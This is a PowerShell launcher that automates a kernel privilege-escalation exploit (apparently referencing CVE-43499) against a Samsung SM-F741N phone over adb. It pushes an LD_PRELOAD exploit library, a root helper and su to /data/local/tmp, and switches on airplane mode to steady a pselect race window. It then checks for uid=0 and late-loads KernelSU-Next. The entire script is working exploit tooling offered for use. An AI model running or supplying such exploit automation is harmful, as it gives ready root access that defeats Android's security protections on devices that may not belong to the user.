# One-click temporary root for SM-F741N (b6q / F741NKSU4EZIH) + KernelSU-Next.
# ASCII only: PowerShell 5.1 reads BOM-less scripts as ANSI.
param([switch]$Force, [int]$IdleSeconds = 180)
$ErrorActionPreference = 'Continue'
$wf = $PSScriptRoot
$payload = Join-Path $wf 'out\b6q\stable.so'
$helper = Join-Path $wf 'out\b6q\rmg-root'
$su = Join-Path $wf 'out\b6q\su'
$ksud = Join-Path (Split-Path $wf -Parent) 'rmg\ezif\ksud-e3q-S928USQU6EZIF-kdp-ksun-3.4.2'
$manager = Join-Path $wf 'out\b6q\KernelSU_Next_v3.4.2.apk'
$local = '/data/local/tmp'
$log = "$local/rmgv2.txt"
$marker = "$local/.rmg_last_boot"

function Get-Device {
  $out = (& adb devices 2>$null) -join "`n"
  if ($out -match '(?m)^(\S+)\s+device$') { return $matches[1] }
  return $null
}

function Sh([string]$cmd) { return ((& adb shell $cmd 2>$null) -join "`n") }

Write-Host '== waiting for device (unlock the phone and allow USB debugging) =='
$deadline = (Get-Date).AddMinutes(5)
while (-not (Get-Device)) {
  if ((Get-Date) -gt $deadline) { throw 'device not connected' }
  Start-Sleep -Seconds 3
}
& adb wait-for-device
Write-Host ("device: " + (Get-Device))

$deadline = (Get-Date).AddMinutes(3)
while ((Get-Date) -lt $deadline) {
  if ((Sh 'getprop sys.boot_completed').Trim() -eq '1') { break }
  Start-Sleep -Seconds 3
}
if ((Sh 'getprop sys.boot_completed').Trim() -ne '1') { throw 'boot not completed (unlock the phone?)' }

# Dirty-boot guard: the boot_id of the last run is kept on the device.
$bootId = (Sh 'cat /proc/sys/kernel/random/boot_id').Trim()
$lastBoot = (Sh "cat $marker 2>/dev/null").Trim()
if (-not $Force -and $bootId -and $lastBoot -eq $bootId) {
  Write-Host ''
  Write-Host 'WARNING: an exploit already ran on this boot.' -ForegroundColor Yellow
  Write-Host 'Run "adb reboot", unlock, then run this again.' -ForegroundColor Yellow
  exit 2
}

& adb push $payload "$local/rmgv2.so" | Out-Null
& adb push $helper "$local/rmg-root" | Out-Null
& adb push $su "$local/su" | Out-Null
Sh "chmod 755 $local/rmgv2.so $local/rmg-root $local/su; rm -f $local/temp_su.sock $log 2>/dev/null; true" | Out-Null
Sh "echo '$bootId' > $marker" | Out-Null

# Idle guard: let boot-time work finish so the race is not disturbed.
$uptime = 0.0
try { $uptime = [double]((Sh 'cat /proc/uptime') -split '\s+')[0] } catch { $uptime = 0 }
if ($uptime -lt $IdleSeconds) {
  $wait = [int]($IdleSeconds - $uptime)
  Write-Host "== idling $wait s for a quiet system =="
  Start-Sleep -Seconds $wait
}

# Radio off: cellular wakeups add scheduling jitter and the pselect window then
# misses. This was the decisive difference between a hit and a miss on b6q.
$prevAirplane = (Sh 'settings get global airplane_mode_on').Trim()
if ($prevAirplane -ne '1') {
  Write-Host '== enabling airplane mode (radio off) =='
  Sh 'cmd connectivity airplane-mode enable' | Out-Null
}
# Wait until the radio really reports POWER_OFF (RIL settles a few seconds later).
$deadline = (Get-Date).AddSeconds(40)
while ((Get-Date) -lt $deadline) {
  $tel = Sh 'dumpsys telephony.registry 2>/dev/null'
  if ($tel -match 'mVoiceRegState=3\(POWER_OFF\)') { break }
  Start-Sleep -Seconds 2
}
Start-Sleep -Seconds 5

Write-Host '== running exploit (single attempt, ~40s) =='
& adb shell "cd $local && CVE43499_ROOT_HELPER=$local/rmg-root EXPLOIT_ATTEMPTS=1 EXPLOIT_ATTEMPT_TIMEOUT_SEC=110 LD_PRELOAD=$local/rmgv2.so /system/bin/true > $log 2>&1; echo exploit_exit=`$?" | Out-Null
(Sh "tail -5 $log") -split "`n" | ForEach-Object { Write-Host "  $_" }

$uid = (Sh "$local/rmg-root -c id").Trim()
Write-Host ''
if ($uid -notmatch 'uid=0') {
  Write-Host "ROOT FAILED: $uid" -ForegroundColor Red
  Write-Host 'Reboot to a clean session and run again (the pselect window is probabilistic).'
  exit 1
}
Write-Host "ROOT OK: $uid" -ForegroundColor Green

# ---- KernelSU-Next late-load through the helper's built-in isolated mount ----
if (Test-Path $ksud) {
  $staged = (Sh "ls -l $local/ksud-s25u-kdp 2>/dev/null").Trim()
  if ($staged -notmatch '4179384') {
    & adb push $ksud "$local/ksud-s25u-kdp" | Out-Null
    Sh "chmod 755 $local/ksud-s25u-kdp" | Out-Null
  }
  Write-Host '== loading KernelSU-Next (helper --late-load) =='
  & adb shell "$local/rmg-root --late-load" 2>&1 | ForEach-Object { Write-Host "  $_" }
  $suid = (Sh 'su -c id').Trim()
  if ($suid -match 'uid=0') {
    Write-Host "KERNELSU OK: $suid" -ForegroundColor Green
    if (Test-Path $manager) {
      & adb install --user 0 -r $manager 2>&1 | Select-String 'Success|Failure' | ForEach-Object { Write-Host "  $_" }
    }
  } else {
    Write-Host "KERNELSU FAILED (root still usable): $suid" -ForegroundColor Yellow
  }
}

if ($prevAirplane -eq '0') {
  Sh 'cmd connectivity airplane-mode disable' | Out-Null
  Write-Host 'airplane mode restored'
}

Write-Host ''
Write-Host "root command : adb shell `"$local/su <command>`"  or  adb shell `"su -c <command>`""
Write-Host 'Temporary: a reboot removes root and KernelSU.'
exit 0
